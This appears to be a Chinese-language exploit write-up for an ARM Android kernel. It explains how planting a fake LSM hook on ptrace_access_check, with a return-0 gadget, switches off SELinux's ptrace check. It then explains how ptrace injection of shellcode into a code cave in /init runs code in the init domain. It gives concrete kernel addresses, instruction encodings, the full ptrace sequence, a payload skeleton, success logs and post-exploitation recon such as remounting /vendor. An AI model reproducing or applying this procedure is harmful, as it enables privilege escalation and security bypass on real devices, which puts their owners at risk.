# 03 · 假 LSM hook（绕 SELinux 的 ptrace 检查） + ptrace 注入 init 域

两条子链：

```
3A  假 security_hook_list 挂 security_hook_heads.ptrace_access_check → 返回 0
      → SELinux 的 ptrace 检查被摘掉 → probe 可以 ptrace(2) pid 1 (/init)
3B  PTRACE_SEIZE/INTERRUPT/GETREGS → 只改 PC 注入 /init 尾部零区
      → PTRACE_SYSCALL 停点 → SETREGS 还原 → cave 清零 → DETACH
      ⟹ 代码在 init 域执行
```

---

## 3A. 假 LSM hook（ptrace_access_check）

### 为什么要它

probe 是 `misysdiagnose` 域起的（**uid 0 + CapEff 0x3fffffffff**），所以：
- `ptrace_may_access()` 里那些 **DAC/capability 检查**（uid/gid、CAP_SYS_PTRACE）本来就过；
- 唯一挡住的是 **SELinux 的 `ptrace_access_check` hook**。

### 手法（`docs/02` 的两笔写）

```
head = security_hook_heads.ptrace_access_check   (设备 0xc1647bc0)
U    = init_uts_ns.nodename                      (设备 0xc160e4e1) —— 假节点放这儿
```

1. 在 `U` 上布置假节点（`struct security_hook_list`，16 B）：

```
= U+0   list.next   = head            ; 遍历到这里就回到表头 → 只剩我们一个
= U+4   list.prev   = 任意
= U+8   head 字段   = head            ; (也可以当观测)
= U+12  hook        = RET0_GADGET
```

2. 用两笔写安装：`*(head+0) = U+0`（`head->next` → 假节点）+ `*(U+4) = head`。

3. 结果：`call_int_hook(ptrace_access_check, ...)` 的链表只剩我们；
   `hook` 返回 0 → **SELinux 的 `ptrace_access_check` 被从链上摘掉** → `ptrace(2)` 对 init 全通。

### return-0 gadget（.data 是 XN，不能用 shellcode）

`vmlinux` `.text` 里搜 `mov r0,#0; bx lr`（`00 00 a0 e3 1e ff 2f e1`）共 8 处，全部在
`__get_user_1/2/4/8`、`__put_user_1/2/4/8` 的异常修复路径上。
用其中一处（vmlinux `0xc05a6b70` = `__get_user_1+0x10`），设备侧统一 delta `+0x680`
（用 arch/arm/lib 的锚点 `__copy_to_user_std` / `__timer_delay` / `dump_stack` 推算）：

```
设备地址 = 0xc05a6b70 + 0x680 = 0xc05a71f0
```

### 之前先用 capable 演练过

同样的手法先挂在 `security_hook_heads.capable`（0xc1647be0）→ `capable() 恒过`：
`init_module` 从 `EPERM` 变 `EACCES`（cap 门过，接着被 SELinux `kernel_read_file` 挡）——
**验证了 fake hook 会真被调到**（panic 现场 LR=`security_capable+0x4c`，r6=head，PC=假节点）。
教训：capable 恒过 ≠ 破 SELinux → 需要第二个 hook 才完成链 → 后来专攻 `ptrace_access_check`。

---

## 3B. 对 /init 的“只改 PC”注入

### 前提（从实测得来）

- PID 1 是静态链接的 `/init`：`/proc/1/maps` 只有一个 r-xp 段 **00008000-0015e000**。
- `/init` 文件大小 1500840；它的**尾部有一段 3160 字节的全零区** `0x15d3a8 .. 0x15e000`
  → 这就是我们的 code cave（不用 mmap 新页）。
- `/proc/1/comm` 可改名（用 `prctl(PR_SET_NAME)`）→ 用来**确认注入的代码真在 init 域跑了**。
- 内核 `panic_on_oops=1` → 全程不能错半步。

### 为什么不是 PTRACE_SINGLESTEP

ARM 4.9 **没有** `arch_has_single_step()` → `ptrace_resume()` 直接 `-EIO`。
所以用 **PTRACE_SYSCALL(24)** 的 entry/exit 停点当作“停住”的锚点，再用 `SETREGS` 回原状态。

### 流程（probe57 起，干净可逆）

```
1. ptrace(PTRACE_SEIZE, 1, 0, 0)                     # 非侵入；需要 3A 的 hook
2. ptrace(PTRACE_INTERRUPT, 1, 0, 0)
3. waitpid(1) → 停
4. ptrace(PTRACE_GETREGS, 1, 0, &regs)               # 原快照（含 sp、pc、lr、r0-r7…）
5. PTRACE_POKEDATA 把 payload 写到 0x15d3a8（按 word 写）
6. PTRACE_POKEDATA 在 cave 里写 orig_pc（一个 word）
7. SETREGS：**只改 nr[15]（pc）= 0x15d3a8** ，其余寄存器保持原快照
8. ptrace(PTRACE_SYSCALL, 1, 0, 0) → waitpid → 停 (entry)
   ptrace(PTRACE_SYSCALL, 1, 0, 0) → waitpid → 停 (exit)  # 停点 r7/r0 可看
9. SETREGS：把原快照全部写回
10. POKEDATA：把 cave 的 3160 B 写回 0 （verify）
11. DETACH
```

**注入的 ARM 代码骨架（28 B，probe57 那版）**

```
e92d408f  push {r0-r3, r7, lr}      ; 保存我们最多会用到的寄存器
e3a070ac  mov  r7, #172             ; __NR_prctl
e3a0000f  mov  r0, #15              ; PR_SET_NAME
e28f100c  adr  r1, name             ; 内联字符串（adr 相对寻址，不依赖栈）
ef000000  svc  #0
e8bd408f  pop  {r0-r3, r7, lr}
e51ff004  ldr  pc, [pc, #-4]        ; 跳到下一 word = orig_pc
<word>    orig_pc                   ; 由 POKEDATA 在 SETREGS 之前写进去
<name>    "LCS-INIT\0"
```

- 用 `adr` 的 inline 字符串，**不碰栈**（上一版把名字写到 `sp-0x400` 把 r2 弄坏了）；
- 用内嵌 `orig_pc` word + `ldr pc,[pc,#-4]` 回去（**不依赖 LR**，因为 `push/pop` 之后 LR 已经不是原值）；
- SETREGS 只改 pc（上一版连 r2/lr 也改了，`push/pop` 保存的是改后值，回来错）。

**命中日志（p57.log）摘要：**

```
P7 bestrun=3160@0015d3a8  sc_addr=0015d3a8
P7 GETREGS pc=000f8a1c sp=... lr=000f35cf cpsr=200f0010
P7 POKEDATA ok=11/11 verify=1
P7 SETREGS(pc only) r=0
P7 SYSCALL1 stop pc=0015d3bc r0=15 r7=172     ← entry
P7 SYSCALL2 stop pc=0015d3bc r0=0  r7=172     ← exit
P7 SETREGS(orig restore) r=0
P7 cave restore w=11/11 verify=1
P7 /proc/1/comm=[LCS-INIT]
P7 DETACH r=0
```

外部验证：`/proc/1/stat` → `1 (LCS-INIT) S`（上一版是 `D`，说明状态没恢复好）。

### 注入之后：init 域能做什么（侦察结果）

- `init`：`CapEff=CapPrm=CapBnd=0x3fffffffff`，`Seccomp=0`，**Threads=1**，`u:r:init:s0`。
- 可读 `/proc/buddyinfo`（Normal/HighMem 都行）、`/proc/modules`（地址全 0）、
  `/sys/kernel/debug`（可列）、`/dev/block` 全表；
- `/dev/block/vendor` 能 O_RDWR 打开（label `vendor_block_device`）、
  **`mount -o remount` `/vendor` 返回 0**（SELinux 不拦）；
- 但 **`/proc/kallsyms` 还是 EACCES**（init 域也读不了）→ 符号只能静态推。

### 注入 payload 的体积约束（写 payload 必看）

- 可写 cave 只有 3160 B、固定地址 `0x15d3a8`；`return word` 偏移 +0x1c。
- **用 `-Os`**；**不要写带指针表的数据结构**（会生成 `.data.rel.ro`，不在我们链接的段里）；
  改成“表驱动”：NUL 分隔字符串 + `u32 tv[]`（offset<<8 | op）数组。
- recon58（-O2, 1704 B）→ recon63（-Os 表驱动, 3001 B / 751 words）→ 可放进 cave。
- 链接脚本（`exploit/recon70.c` 配套）：`.text.entry + .text* + .rodata*`，`-T` 指定 0x15d3a8，
  丢 `.ARM.exidx`，`readelf -r` 必须为空（无重定位）。
- 输出协议：把文本写到 `(sp0 - 0x3000)`：`[0]='REC1'(0x31434552)`, `[4]=len`, `[8..]=文本`；
  每写一段更新 len；最后执行一次 `getpid()`(r7=20) 当「结束标记」syscall。
  probe 侧用 PTRACE_SYSCALL 循环等 `r7==20 && r0==1` 的 exit-stop，然后走还原。
